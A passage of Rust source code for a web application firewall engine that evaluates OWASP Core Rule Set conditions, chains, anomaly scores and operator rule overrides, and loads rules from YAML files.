    /// of a plaintext payload is base64 noise and only the untransformed form
    /// can carry the pattern; CRS-930110 ends in `t:cmdLine`, which turns the
    /// `;` of `..;` into a space.
    ///
    /// A form that satisfies the condition is what [`Self::hits`] and
    /// [`Self::advance`] record, as `ModSecurity` records the value as it stood
    /// when the operator matched in `MATCHED_VAR` and takes `TX:N` from it.
    multi_match: bool,
    /// `!@op`: the condition holds for values the matcher rejects.
    negate: bool,
    /// Bind this condition's regex groups to `tx:0..` for later conditions.
    capture: bool,
}

impl Condition {
    /// Whether one form of a value satisfies this condition: the matcher's
    /// verdict, inverted under `!@op`. A comparison that cannot be made at all
    /// satisfies neither polarity.
    fn accepts(&self, subject: &str, ctx: &RequestCtx, state: &ChainState<'_>) -> bool {
        match self.matcher.test(subject, ctx, state) {
            Outcome::Match => !self.negate,
            Outcome::NoMatch => self.negate,
            Outcome::Unresolvable => false,
        }
    }

    /// The forms of `value` this condition tests, in the order it tests them:
    /// the fully transformed value, or under [`Self::multi_match`] the value
    /// itself followed by its form after every step that changed it.
    ///
    /// Materialised for the chain paths ([`Self::hits`], [`Self::advance`]),
    /// which keep the forms that matched; [`Self::matches_any`] tests them in
    /// place.
    fn subjects<'v>(&self, value: Cow<'v, str>) -> Vec<Cow<'v, str>> {
        if !self.multi_match {
            return vec![self.transform.apply(&value).map_or(value, Cow::Owned)];
        }
        let stages = self.transform.stages(&value);
        let mut subjects = Vec::with_capacity(stages.len() + 1);
        subjects.push(value);
        subjects.extend(stages.into_iter().map(Cow::Owned));
        subjects
    }

    /// Short-circuiting test used for the head of every rule.
    ///
    /// Allocation-free on the hot path: the surfaces are already normalised in
    /// the [`RequestView`], the transformation chain borrows when it changes
    /// nothing, and an ordinary request is answered by the first surface that
    /// fails without recording anything about the match.
    ///
    /// Reads the values from `sides` only ([`CompiledRule::matches_part`]).
    fn matches_any(&self, view: &RequestView<'_>, sides: Sides) -> bool {
        let CondField::Request(field) = &self.field else {
            // A bare `matched_value` / `tx:N` head has nothing to read; the
            // loader rejects it, so this is unreachable in a loaded rule set.
            return false;
        };
        if matches!(field, Field::ArgsOffDomainUrl) {
            return self.matches_off_domain_arg(view, sides);
        }
        let empty = ChainState::default();
        field.any_value_masked(view, sides, |value| {
            if self.multi_match {
                // The untransformed value first: it is the form a plaintext
                // payload matches in, and testing it needs no transformation.
                return self.accepts(value, view.ctx, &empty)
                    || view
                        .stages(&self.transform, value)
                        .is_some_and(|stages| stages.iter().any(|stage| self.accepts(stage, view.ctx, &empty)));
            }
            let transformed = view.transformed(&self.transform, value);
            let subject = transformed.as_deref().unwrap_or(value);
            self.accepts(subject, view.ctx, &empty)
        })
    }

    /// Evaluate `CRS-931130` off-domain URL reference semantics: regex capture
    /// group 1 extracts the referenced host from each `ARGS` value and matches
    /// only when that host is non-empty and differs from the request `Host`
    /// header (case-insensitive, port stripped).
    fn matches_off_domain_arg(&self, view: &RequestView<'_>, sides: Sides) -> bool {
        let CompiledMatcher::Regex(re) = &self.matcher else {
            return false;
        };
        let raw_req_host = view
            .ctx
            .headers
            .get("host")
            .map_or(view.ctx.host.as_str(), String::as_str);
        let req_host = strip_host_port(raw_req_host).to_ascii_lowercase();
        let found = Field::any_surface(Surfaces(Surfaces::ARGS).within(sides), view, &mut |value| {
            let transformed = view.transformed(&self.transform, value);
            let subject = transformed.as_deref().unwrap_or(value);
            let Some(caps) = re.captures(subject) else {
                return false;
            };
            let Some(captured) = caps.get(1) else {
                return false;
            };
            let target_host = strip_host_port(captured.as_str()).to_ascii_lowercase();
            let same_or_subdomain = !req_host.is_empty()
                && (target_host == req_host
                    || target_host
                        .strip_suffix(&req_host)
                        .is_some_and(|prefix| prefix.ends_with('.')));
            !target_host.is_empty() && !same_or_subdomain
        });
        if self.negate { !found } else { found }
    }

    /// Every value of this condition's field that satisfies it, transformed.
    ///
    /// Used for the head of a chained rule, which is re-evaluated one value at
    /// a time so each hit can drive the chain on its own — see
    /// [`CompiledRule::matches`]. Under [`Self::multi_match`] each form that
    /// satisfies the condition is a hit of its own, carrying the text the
    /// operator matched. Reads the values from `sides` only.
    fn hits<'v>(&self, view: &'v RequestView<'_>, sides: Sides) -> Vec<Cow<'v, str>> {
        let CondField::Request(field) = &self.field else {
            return Vec::new();
        };
        let empty = ChainState::default();
        let mut hits: Vec<Cow<'v, str>> = Vec::new();
        for value in field.collect_values_masked(view, sides) {
            for subject in self.subjects(value) {
                if self.accepts(&subject, view.ctx, &empty) {
                    hits.push(subject);
                }
            }
        }
        hits
    }

    /// Seed a fresh chain state from one value this condition matched.
    ///
    /// `MATCHED_VARS` becomes exactly that value and `TX:N` its capture groups,
    /// which is what a chain link expects to read: for a per-parameter field the
    /// value is one parameter, not the surface it came from.
    fn bind<'v>(&self, hit: Cow<'v, str>, state: &mut ChainState<'v>) {
        if self.capture
            && let CompiledMatcher::Regex(re) = &self.matcher
            && let Some(groups) = re.captures(&hit)
        {
            state.captures = groups
                .iter()
                .map(|group| group.map_or_else(String::new, |m| m.as_str().to_owned()))
                .collect();
        }
        state.matched = vec![hit];
    }

    /// Evaluate inside a chain, threading `state` forward.
    ///
    /// Returns `false` as soon as no value satisfies the condition, so the
    /// remaining links are never evaluated.
    ///
    /// What is recorded in `state` is the **transformed** text, because that is
    /// what `ModSecurity` puts in `MATCHED_VARS` and `TX:N`: a later link must
    /// see what its predecessor actually matched.
    fn advance<'v>(&self, view: &'v RequestView<'_>, state: &mut ChainState<'v>) -> bool {
        let values: Vec<Cow<'v, str>> = match &self.field {
            CondField::Request(field) => field.collect_values(view),
            CondField::MatchedValue => std::mem::take(&mut state.matched),
            CondField::Capture(n) => state
                .captures
                .get(usize::from(*n))
                .cloned()
                .map(Cow::Owned)
                .into_iter()
                .collect(),
        };

        let mut hits: Vec<Cow<'v, str>> = Vec::new();
        for value in values {
            // The forms are owned or moved, so a matching one can go into
            // `hits` without keeping a borrow of `value` alive.
            for subject in self.subjects(value) {
                if self.accepts(&subject, view.ctx, state) {
                    hits.push(subject);
                }
            }
        }
        let Some(first) = hits.first() else {
            return false;
        };

        if self.capture
            && let CompiledMatcher::Regex(re) = &self.matcher
            && let Some(groups) = re.captures(first)
        {
            state.captures = groups
                .iter()
                .map(|group| group.map_or_else(String::new, |m| m.as_str().to_owned()))
                .collect();
        }
        state.matched = hits;
        true
    }
}

/// The four `ModSecurity` severities CRS actually uses, in the order that
/// decides how much a matching rule contributes to the anomaly score.
///
/// Upstream pairs each one with a fixed `tx.*_anomaly_score` variable — the
/// pairing is not a convention, it is exhaustive across all 625 rules of CRS
/// v4.25.0: every `severity:'CRITICAL'` rule adds `%{tx.critical_anomaly_score}`,
/// every `severity:'WARNING'` rule adds `%{tx.warning_anomaly_score}`, and so
/// on, with no cross terms.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum Severity {
    /// `severity:'NOTICE'` — upstream weight 2.
    Notice,
    /// `severity:'WARNING'` — upstream weight 3.
    Warning,
    /// `severity:'ERROR'` — upstream weight 4.
    Error,
    /// `severity:'CRITICAL'` — upstream weight 5.
    Critical,
}

impl Severity {
    /// Parse the `severity:` field of a rule.
    ///
    /// The four CRS names are the canonical spellings. `high` / `medium` /
    /// `low` are accepted because an earlier generation of the converter
    /// emitted them for the response-phase rule files (`high` was its rendering
    /// of upstream `ERROR`); they map onto the CRS scale rather than being
    /// silently dropped.
    ///
    /// Returns `None` for anything else so the caller can decide — and record —
    /// what an unrecognised severity means, instead of guessing quietly.
    fn parse(name: &str) -> Option<Self> {
        match name.trim().to_ascii_lowercase().as_str() {
            "critical" | "emergency" | "alert" => Some(Self::Critical),
            "error" | "high" => Some(Self::Error),
            "warning" | "medium" => Some(Self::Warning),
            "notice" | "info" | "debug" | "low" => Some(Self::Notice),
            _ => None,
        }
    }

    /// Canonical CRS spelling, used in operator-facing diagnostics.
    const fn label(self) -> &'static str {
        match self {
            Self::Critical => "critical",
            Self::Error => "error",
            Self::Warning => "warning",
            Self::Notice => "notice",
        }
    }
}

/// What a matching rule does, mirroring the `ModSecurity` disruptive actions
/// CRS actually uses.
///
/// The distinction is the whole point of the scoring model and it is easy to
/// get backwards: in `ModSecurity` the `block` keyword does **not** mean
/// "deny". It means "apply whatever `SecDefaultAction` says", and CRS ships
/// `SecDefaultAction "phase:2,log,auditlog,pass"`, so a `block` rule
/// contributes its severity to the anomaly score and lets the request
/// continue. Only `deny` is unconditional, and across CRS v4.25.0 exactly six
/// rules use it — `901001`, `901500` (configuration errors) and the four
/// blocking-evaluation rules `949110` / `949111` / `959100` / `959101`, which
/// are the threshold comparison itself.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum RuleAction {
    /// `block` upstream: add this rule's severity score, keep evaluating.
    Score,
    /// `deny` upstream: block immediately, whatever the score is. Reserved for
    /// hand-written rules that must be unconditional (CVE virtual patches);
    /// no converted CRS rule carries it.
    Deny,
    /// `log` / `pass` upstream: record the match, contribute nothing.
    Log,
}

impl RuleAction {
    fn parse(name: &str) -> Option<Self> {
        match name.trim().to_ascii_lowercase().as_str() {
            "block" | "score" => Some(Self::Score),
            "deny" | "drop" | "reject" => Some(Self::Deny),
            "log" | "pass" | "alert" => Some(Self::Log),
            _ => None,
        }
    }

    /// Canonical spelling for the admin API, the CLI and diagnostics.
    ///
    /// `score` rather than `block` on purpose: `block` is upstream's word for
    /// "do what `SecDefaultAction` says", and rendering it in an operator-facing
    /// list is what makes people read a scoring rule as an unconditional deny.
    const fn label(self) -> &'static str {
        match self {
            Self::Score => "score",
            Self::Deny => "deny",
            Self::Log => "log",
        }
    }
}

// ── Operator rule overrides ───────────────────────────────────────────────────

/// What an operator has done to one loaded CRS rule.
///
/// This is the *effective* state the request path reads, already resolved from
/// the `rule_overrides` row. Deliberately three states and not a bool: "off" and
/// "on but recorded only" are different postures, and collapsing them is how a
/// tuning exercise turns into a hole nobody can see.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub enum RuleState {
    /// No override, or one that restores the rule's declared behaviour.
    #[default]
    Active,
    /// The rule is not evaluated at all. It cannot match, cannot score and
    /// cannot appear in any log — this is a hole in the rule set by definition.
    Disabled,
    /// The rule is still evaluated and every match is written to the audit log,
    /// but it contributes **nothing** to the anomaly score, so it can no longer
    /// block on its own or help another rule reach the threshold.
    LogOnly,
}

impl RuleState {
    /// Canonical spelling for the API, the CLI and log lines.
    #[must_use]
    pub const fn as_str(self) -> &'static str {
        match self {
            Self::Active => "active",
            Self::Disabled => "disabled",
            Self::LogOnly => "log_only",
        }
    }

    /// Resolve a `rule_overrides` row into the state the request path applies.
    ///
    /// Shared by the write path (so the API can refuse a row that means nothing
    /// *before* it is stored) and the load path (so a row written straight into
    /// the database is read the same way). The two cannot drift.
    ///
    /// Precedence is `enabled = false` first: a row that both switches a rule
    /// off and asks for an action is contradictory, and the safe reading of a
    /// contradiction is the one that does not leave a rule scoring when the
    /// operator believed it was off. [`Self::from_row`] reports that case so the
    /// API can reject it outright rather than pick for the operator.
    pub fn from_row(enabled: Option<bool>, action_override: Option<&str>) -> Result<Self, RuleOverrideError> {
        let action = match action_override.map(str::trim).filter(|a| !a.is_empty()) {
            None => None,
            Some(a) => Some(match a.to_ascii_lowercase().as_str() {
                "log" | "pass" => Self::LogOnly,
                // The declared action, whatever it is, is restored. This is what
                // lets a per-host row cancel a global downgrade.
                "block" | "score" => Self::Active,
                _ => return Err(RuleOverrideError::UnsupportedAction(a.to_owned())),
            }),
        };
        match (enabled, action) {
            (Some(false), None) => Ok(Self::Disabled),
            (Some(false), Some(_)) => Err(RuleOverrideError::Contradictory),
            (_, Some(state)) => Ok(state),
            (Some(true), None) => Ok(Self::Active),
            (None, None) => Err(RuleOverrideError::Empty),
        }
    }
}

/// Why a `rule_overrides` row cannot be turned into a [`RuleState`].
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum RuleOverrideError {
    /// `action_override` names something the request path cannot carry out.
    UnsupportedAction(String),
    /// The row switches the rule off *and* asks for an action.
    Contradictory,
    /// Both `enabled` and `action_override` are null — the row changes nothing.
    Empty,
}

impl fmt::Display for RuleOverrideError {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            Self::UnsupportedAction(a) => write!(
                f,
                "unsupported action_override {a:?}: only \"log\" (evaluate and record, contribute no \
                 score) and \"block\" (restore the rule's declared action) are implemented"
            ),
            Self::Contradictory => write!(
                f,
                "enabled = false together with an action_override is contradictory: a rule that is \
                 not evaluated cannot carry out an action"
            ),
            Self::Empty => write!(
                f,
                "the override sets neither enabled nor action_override, so it would change nothing"
            ),
        }
    }
}

impl std::error::Error for RuleOverrideError {}

/// One `rule_overrides` row, as handed to [`OWASPCheck::load_overrides`].
#[derive(Debug, Clone)]
pub struct RuleOverrideSpec {
    /// The rule this applies to, as `CRS-942100` or bare `942100`.
    pub rule_id: String,
    /// `HostConfig::code` this override is scoped to, or `None` for every host.
    pub host_code: Option<String>,
    /// The effective state, already resolved by [`RuleState::from_row`].
    pub state: RuleState,
}

/// Effective state of every loaded rule, for one scope.
///
/// Two dense slices indexed by the rule's position in [`OWASPCheck::rules`] /
/// [`OWASPCheck::response_rules`]. Not a map: the request path needs the state
/// of *every* rule it walks, so a direct index is one bounds check where a hash
/// lookup would be a hash plus a probe, 288 times per request.
struct RuleStates {
    request: Box<[RuleState]>,
    response: Box<[RuleState]>,
}

impl RuleStates {
    fn active(request: usize, response: usize) -> Self {
        Self {
            request: vec![RuleState::Active; request].into_boxed_slice(),
            response: vec![RuleState::Active; response].into_boxed_slice(),
        }
    }

    fn set(&mut self, index: RuleIndex, state: RuleState) {
        let slice = if index.response {
            &mut self.response
        } else {
            &mut self.request
        };
        if let Some(slot) = slice.get_mut(index.position) {
            *slot = state;
        }
    }

    fn counts(&self) -> (usize, usize) {
        let all = self.request.iter().chain(self.response.iter());
        all.fold((0, 0), |(disabled, log_only), state| match state {
            RuleState::Disabled => (disabled.saturating_add(1), log_only),
            RuleState::LogOnly => (disabled, log_only.saturating_add(1)),
            RuleState::Active => (disabled, log_only),
        })
    }
}

impl Clone for RuleStates {
    fn clone(&self) -> Self {
        Self {
            request: self.request.clone(),
            response: self.response.clone(),
        }
    }
}

/// The published override snapshot the request path reads.
struct OverrideSnapshot {
    /// Applies to every host that has no rows of its own.
    global: RuleStates,
    /// `HostConfig::code` → that host's states, with the global layer already
    /// folded in at load time. Empty in the common case, and then never probed.
    per_host: HashMap<String, RuleStates>,
}

impl OverrideSnapshot {
    /// The states governing `host_code`. One hash lookup, and not even that when
    /// no host-scoped override exists.
    fn for_host(&self, host_code: &str) -> &RuleStates {
        if self.per_host.is_empty() {
            return &self.global;
        }
        self.per_host.get(host_code).unwrap_or(&self.global)
    }
}

/// Where one rule lives inside [`OWASPCheck`].
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
struct RuleIndex {
    /// `true` for [`OWASPCheck::response_rules`], `false` for the request half.
    response: bool,
    position: usize,
}

/// Outcome of an [`OWASPCheck::load_overrides`] call.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct OverrideLoadReport {
    /// Overrides now on the request path.
    pub applied: usize,
    /// Rule ids that are not in the loaded set. Their rows are inert; the
    /// operator is told so rather than left believing a typo took effect.
    pub unknown_rule_ids: Vec<String>,
    /// Rules switched off in at least one scope.
    pub disabled: usize,
    /// Rules downgraded to record-only in at least one scope.
    pub log_only: usize,
    /// Hosts carrying at least one host-scoped override.
    pub hosts: usize,
}

/// One loaded CRS rule, as the admin API and the CLI need to show it.
///
/// Built on demand from the compiled rule and its load-time metadata, so the
/// list an operator reads is by construction the list the request path runs —
/// there is no second registry to fall out of step.
#[derive(Debug, Clone)]
pub struct RuleDescriptor {
    /// Engine rule id (`CRS-942100`).
    pub id: String,
    /// Upstream numeric `SecRule` id, when the source declares one.
    pub crs_id: Option<u32>,
    /// Rule name / `msg`.
    pub name: String,
    /// Attack class from the rule file (`sqli`, `xss`, …).
    pub category: String,
    /// File the rule was loaded from.
    pub source: String,
    /// CRS severity label (`critical` / `error` / `warning` / `notice`).
    pub severity: &'static str,
    /// Anomaly score a match adds at the configured weights, before any
    /// override. `0` for a rule whose declared action is `log`.
    pub score: u32,
    /// Minimum `owasp_paranoia` at which this rule is evaluated.
    pub paranoia: u8,
    /// `request` or `response`.
    pub phase: &'static str,
    /// What the rule file declares (`score` / `deny` / `log`).
    pub declared_action: &'static str,
    /// The operator override in force for the queried scope.
    pub state: RuleState,
}

/// The severity-to-score map and the blocking threshold, resolved once at load
/// time from [`OwaspConfig`].
///
/// Held by value inside [`OWASPCheck`] so the request path reads plain `u32`s
/// with no indirection and no lock.
#[derive(Debug, Clone, Copy)]
struct AnomalyScoring {
    enabled: bool,
    critical: u32,
    error: u32,
    warning: u32,
    notice: u32,
    inbound_threshold: u32,
    /// The response-phase threshold (`tx.outbound_anomaly_score_threshold`,
    /// upstream 4). Deliberately a second number: see
    /// [`OwaspConfig::outbound_anomaly_score_threshold`].
    outbound_threshold: u32,
}

impl AnomalyScoring {
    const fn score_for(self, severity: Severity) -> u32 {
        match severity {
            Severity::Critical => self.critical,
            Severity::Error => self.error,
            Severity::Warning => self.warning,
            Severity::Notice => self.notice,
        }
    }

    /// `true` when one rule of this severity reaches the threshold on its own.
    const fn blocks_alone(self, severity: Severity) -> bool {
        self.score_for(severity) >= self.inbound_threshold
    }

    /// The response-phase counterpart of [`Self::blocks_alone`].
    ///
    /// With the shipped numbers this is true of `error` and `critical` — which
    /// is upstream's behaviour, not a local decision: the CRS response rules are
    /// all `ERROR` or `CRITICAL` and the outbound threshold is 4.
    const fn condemns_alone(self, severity: Severity) -> bool {
        self.score_for(severity) >= self.outbound_threshold
    }
}

impl From<&OwaspConfig> for AnomalyScoring {
    fn from(cfg: &OwaspConfig) -> Self {
        Self {
            enabled: cfg.anomaly_scoring,
            critical: cfg.critical_anomaly_score,
            error: cfg.error_anomaly_score,
            warning: cfg.warning_anomaly_score,
            notice: cfg.notice_anomaly_score,
            // A zero threshold is rejected by `OwaspConfig::validate`, but this
            // type is also reachable from `Default`, so clamp rather than trust:
            // 0 would be reached by a request that matched nothing at all.
            inbound_threshold: cfg.inbound_anomaly_score_threshold.max(1),
            outbound_threshold: cfg.outbound_anomaly_score_threshold.max(1),
        }
    }
}

impl Default for AnomalyScoring {
    fn default() -> Self {
        Self::from(&OwaspConfig::default())
    }
}

/// One rule that matched a request.
///
/// Named for the common case, but it also carries the matches that contribute
/// *nothing*: a rule whose declared action is `log`, and a rule an operator
/// downgraded to [`RuleState::LogOnly`]. Those are recorded — that is the whole
/// point of a log-only rule — and excluded from every arithmetic and every
/// operator-facing "N rule(s) contributed" count by [`Self::scored`].
struct Contribution<'r> {
    id: &'r str,
    /// Upstream numeric CRS id, when the rule declares one. See
    /// [`CompiledRule::crs_id`].
    crs_id: Option<u32>,
    name: &'r str,
    severity: Severity,
    score: u32,
    /// `false` for a record-only match: it is written to the audit log and
    /// nowhere else.
    scored: bool,
}

/// Outcome of walking one phase's rule list.
enum Evaluation<'r> {
    /// Every in-scope rule was evaluated; `score` is the total the threshold is
    /// compared against.
    Scored {
        score: u32,
        contributions: Vec<Contribution<'r>>,
    },
    /// A rule with `action: deny` matched, which settles the verdict on its own.
    /// The walk stopped there, so `contributions` is what had been recorded up
    /// to and including it.
    Denied {
        rule: &'r CompiledRule,
        contributions: Vec<Contribution<'r>>,
    },
}

struct CompiledRule {
    id: String,
    /// The upstream `SecRule` id (`942100`) behind [`Self::id`]
    /// (`CRS-942100`), when the source file declares one.
    crs_id: Option<u32>,
    name: String,
    paranoia: u8,
    head: Condition,
    /// Additional conditions that must all hold (`ModSecurity` `chain`).
    /// Empty for an ordinary rule.
    chain: Vec<Condition>,
    /// Weight this rule adds to the inbound anomaly score when it matches.
    severity: Severity,
    /// Whether a match scores, denies outright, or is recorded only.
    action: RuleAction,
    /// How the rule's match splits between the request head and the body,
    /// decided once at load time by [`RuleSplit::of`].
    split: RuleSplit,
}

/// How one rule's match splits between the request head and the body window.
///
/// A rule matches when some value of its head condition satisfies the head
/// and carries the chain. Every such value comes from the head or from the
/// body, so the match is "some head value does" or "some body value does".
/// When no chain link reads the body, whether a head value carries the chain
/// depends on that value and the head alone, so the first half is the same in
/// every evaluation of one request: [`CrsHeadMemo`] keeps it as one bit, and a
/// later body window evaluates only the second half.
///
/// The rule's contribution to the score is untouched: the memo keeps whether
/// the rule matched, never a score, and every evaluation still adds the full
/// contribution of every matching rule.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum RuleSplit {
    /// `matches = head part || body part`; `head_only` when the head
    /// condition reads no body-side value, so the body part is never true.
    Split { head_only: bool },
    /// A chain link reads the body or a response surface, or the head
    /// condition reads a response surface: evaluated in full every time.
    Opaque,
}

impl RuleSplit {
    /// Classify a rule from its conditions.
    fn of(head: &Condition, chain: &[Condition]) -> Self {
        let CondField::Request(field) = &head.field else {
            return Self::Opaque;
        };
        let head_sides = field.side_mask();
        if head_sides.has(Sides::RESPONSE) {
            return Self::Opaque;
        }
        // A link reading `matched_value` or `tx:N` reads what the head value
        // produced; a link reading the request must read the head alone.
        let links_read_head_only = chain.iter().all(|link| match &link.field {
            CondField::Request(field) => field.side_mask() == Sides::HEAD,
            CondField::MatchedValue | CondField::Capture(_) => true,
        });
        if !links_read_head_only {
            return Self::Opaque;
        }
        Self::Split {
            head_only: !head_sides.has(Sides::BODY),
        }
    }
}

/// The head part of each request rule's match ([`RuleSplit`]) for one
/// request, kept across that request's evaluations: the header phase and
/// every body window.
///
/// Guarded by a fingerprint of everything a head part can read, plus the
/// request id and the generation of the rule list. An evaluation whose
/// fingerprint differs clears the memo first, so a state reused for another
/// request, a head an engine step changed, or a replaced rule list never
/// reads a bit computed for something else.
#[derive(Debug, Clone, Default)]
pub(crate) struct CrsHeadMemo {
    /// Fingerprint the bits below belong to; `None` before first use.
    key: Option<u64>,
    /// One bit per request rule: whether its head part is known.
    known: Vec<u64>,
    /// One bit per request rule: its head part, valid where `known` is set.
    head: Vec<u64>,
}

impl CrsHeadMemo {
    /// A memo that knows nothing yet.
    pub(crate) const fn new() -> Self {
        Self {
            key: None,
            known: Vec::new(),
            head: Vec::new(),
        }
    }

    /// Make this the memo of `key` over `rules` request rules, clearing it
    /// when it belonged to anything else.
    fn bind(&mut self, key: u64, rules: usize) {
        let words = rules.div_ceil(64);
        if self.key == Some(key) && self.known.len() == words {
            return;
        }
        self.key = Some(key);
        self.known.clear();
        self.known.resize(words, 0);
        self.head.clear();
        self.head.resize(words, 0);
    }

    /// The head part of rule `position`, when it is known.
    fn get(&self, position: usize) -> Option<bool> {
        let (word, bit) = (position / 64, 1u64 << (position % 64));
        let known = self.known.get(word).is_some_and(|w| w & bit != 0);
        known.then(|| self.head.get(word).is_some_and(|w| w & bit != 0))
    }

    /// Record the head part of rule `position`.
    fn set(&mut self, position: usize, matched: bool) {
        let (word, bit) = (position / 64, 1u64 << (position % 64));
        if let (Some(known), Some(head)) = (self.known.get_mut(word), self.head.get_mut(word)) {
            *known |= bit;
            if matched {
                *head |= bit;
            } else {
                *head &= !bit;
            }
        }
    }
}

impl CompiledRule {
    /// `true` when any condition of this rule reads a response surface.
    ///
    /// Such a rule belongs to the response pipeline and to nothing else: in the
    /// request phase its response conditions read `None`, so it can neither
    /// match nor be usefully evaluated there. The chain is inspected as well as
    /// the head, because a rule whose head is `RESPONSE_STATUS`-free but which
    /// chains a `RESPONSE_BODY` link is still a `phase:4` rule.
    fn reads_response(&self) -> bool {
        let reads = |condition: &Condition| match &condition.field {
            CondField::Request(field) => field.is_response(),
            CondField::MatchedValue | CondField::Capture(_) => false,
        };
        reads(&self.head) || self.chain.iter().any(reads)
    }

    /// `true` when some value of the head's field satisfies the head **and**
    /// carries the whole chain.
    ///
    /// The chain is evaluated **once per matching head value**, not once for
    /// all of them together.  That is what `ARGS` means: upstream runs the rule
    /// against one parameter at a time, so `MATCHED_VARS` and `TX:N` inside the
    /// chain describe *that* parameter.  Evaluating the chain once against the
    /// union is what broke CRS-942440's `^(?:JWT|token)$` exemption — the
    /// exemption can only ever be true of a single parameter value, never of a
    /// whole query string — and what made CRS-942130's capture equality read
    /// the `name=value` separator of an unrelated parameter.
    ///
    /// For a single-valued head this is one iteration, i.e. exactly the old
    /// behaviour.
    fn matches(&self, view: &RequestView<'_>) -> bool {
        self.matches_part(view, Sides::ALL)
    }

    /// [`Self::matches`] over the head condition's values from `sides` only.
    ///
    /// For a [`RuleSplit::Split`] rule, `matches` equals the head part
    /// ([`Sides::HEAD`]) or the body part ([`Sides::BODY`]).
    fn matches_part(&self, view: &RequestView<'_>, sides: Sides) -> bool {
        // The cheap short-circuiting test runs first for every rule, chained or
        // not, so ordinary traffic pays exactly what it paid before chains
        // existed.  Only a request that already satisfies the head is walked a
        // second time to record which values matched.
        if !self.head.matches_any(view, sides) {
            return false;
        }
        if self.chain.is_empty() {
            return true;
        }
        self.head.hits(view, sides).into_iter().any(|hit| {
            let mut state = ChainState::default();
            self.head.bind(hit, &mut state);
            self.chain.iter().all(|link| link.advance(view, &mut state))
        })
    }

    /// [`Self::matches`], with the head part of a split rule taken from
    /// `memo` when this request already computed it, and stored there when it
    /// did not. `position` is the rule's place in the request rule list.
    ///
    /// The result is the same as [`Self::matches`] in every case.
    fn matches_memo(&self, position: usize, view: &RequestView<'_>, memo: Option<&mut CrsHeadMemo>) -> bool {
        let (Some(memo), RuleSplit::Split { head_only }) = (memo, self.split) else {
            return self.matches(view);
        };
        let head = memo.get(position).unwrap_or_else(|| {
            let head = self.matches_part(view, Sides::HEAD);
            memo.set(position, head);
            head
        });
        head || (!head_only && self.matches_part(view, Sides::BODY))
    }
}

// ── Loader ────────────────────────────────────────────────────────────────────

/// Wordlist load outcome, cached per file name so a failure is reported the
/// same way for every rule referencing it and a success is compiled once.
type WordlistResult = Result<Arc<AhoCorasick>, String>;

/// Load-time metadata that the request path never reads.
///
/// Held in a vector parallel to the compiled rules rather than inside
/// [`CompiledRule`], so the struct the hot loop walks does not grow two more
/// pointers per rule for the sake of an admin listing.
struct RuleMeta {
    category: Box<str>,
    /// The file the rule came from. `Arc` because one file contributes tens of
    /// rules and the string is only ever read.
    source: Arc<str>,
}

struct Loader {
    rules: Vec<(CompiledRule, RuleMeta)>,
    summary: LoadSummary,
    /// Directory holding `pm_from_file` wordlists; `None` when the rules did
    /// not come from a directory (in that case `pm_from_file` is rejected
    /// rather than silently skipped).
    data_dir: Option<PathBuf>,
    wordlists: HashMap<String, WordlistResult>,
    /// Distinct `t:` chains seen so far, so equal chains share one id and one
    /// memo slot per request.
    chain_ids: HashMap<Vec<Transform>, u32>,
}

impl Loader {
    fn new(data_dir: Option<PathBuf>) -> Self {
        Self {
            rules: Vec::new(),
            summary: LoadSummary::default(),
            data_dir,
            wordlists: HashMap::new(),
            chain_ids: HashMap::new(),
        }
    }

    /// Resolve a declared `t:` list to an interned chain.
    fn transform_chain(&mut self, position: &str, names: &[String]) -> Result<TransformChain, RejectReason> {
        let steps = TransformChain::parse_steps(position, names)?;
        let next = u32::try_from(self.chain_ids.len()).unwrap_or(TransformChain::UNINTERNED);
        let id = *self.chain_ids.entry(steps.clone()).or_insert(next);
        Ok(TransformChain {
            id,
            steps: steps.into_boxed_slice(),
        })
    }

    fn push_source_error(&mut self, source: String, error: String) {
        self.summary.source_errors.push(SourceError { source, error });
    }

    fn add_source(&mut self, source: &str, content: &str) {
        let ruleset: RuleSet = match serde_yaml::from_str(content) {
            Ok(parsed) => parsed,
            Err(e) => {
                self.push_source_error(source.to_owned(), e.to_string());
                return;
            }
        };

        let origin: Arc<str> = Arc::from(source);
        for rule in ruleset.rules {
            self.summary.attempted = self.summary.attempted.saturating_add(1);
            let rule_id = rule.id.clone();
            let category = Box::from(rule.category.as_str());
            match self.compile(rule) {
                Ok(compiled) => self.rules.push((
                    compiled,
                    RuleMeta {
                        category,
                        source: Arc::clone(&origin),
                    },
                )),
                Err(reason) => self.summary.rejected.push(RejectedRule {
                    rule_id,
                    source: source.to_owned(),
                    reason,
                }),
            }
        }
        self.summary.compiled = self.rules.len();
    }

    fn compile(&mut self, rule: YamlRule) -> Result<CompiledRule, RejectReason> {
        // `capture` binds tx:0..tx:N for the conditions that follow; the count
        // is carried forward so a `tx:N` read that nothing produces is rejected
        // at load time instead of never matching at runtime.
        let mut bound_captures = 0usize;

        // `matched_value` / `tx:N` read what an earlier condition produced, so
        // they mean nothing as the head of a rule.
        if !matches!(parse_cond_field(&rule.field), Some(CondField::Request(_))) {
            return Err(RejectReason::UnsupportedField(rule.field.clone()));
        }
        let head = self.compile_condition(
            "head",
            &rule.field,
            &rule.operator,
            &rule.value,
            &rule.transform,
            rule.multi_match,
            rule.negate,
            rule.capture,
            &mut bound_captures,
        )?;

        let mut chain = Vec::with_capacity(rule.chain.len());
        for (index, link) in rule.chain.iter().enumerate() {
            let position = format!("chain[{index}]");
            let condition = self
                .compile_condition(
                    &position,
                    &link.field,
                    &link.operator,
                    &link.value,
                    &link.transform,
                    link.multi_match,
                    link.negate,
                    link.capture,
                    &mut bound_captures,
                )
                .map_err(|reason| match reason {
                    already @ (RejectReason::Chain { .. }
                    | RejectReason::CaptureWithoutRegex { .. }
                    | RejectReason::UnsupportedTransformation { .. }
                    | RejectReason::UnresolvedCapture { .. }) => already,
                    inner => RejectReason::Chain {
                        position: position.clone(),
                        detail: inner.to_string(),
                    },
                })?;
            chain.push(condition);
        }

        // Severity and action decide *how* a match is enforced, so an
        // unreadable value must not silently pick a weaker enforcement. Both
        // fall back to the strongest CRS-compatible reading and are recorded.
        let severity = Severity::parse(&rule.severity).unwrap_or_else(|| {
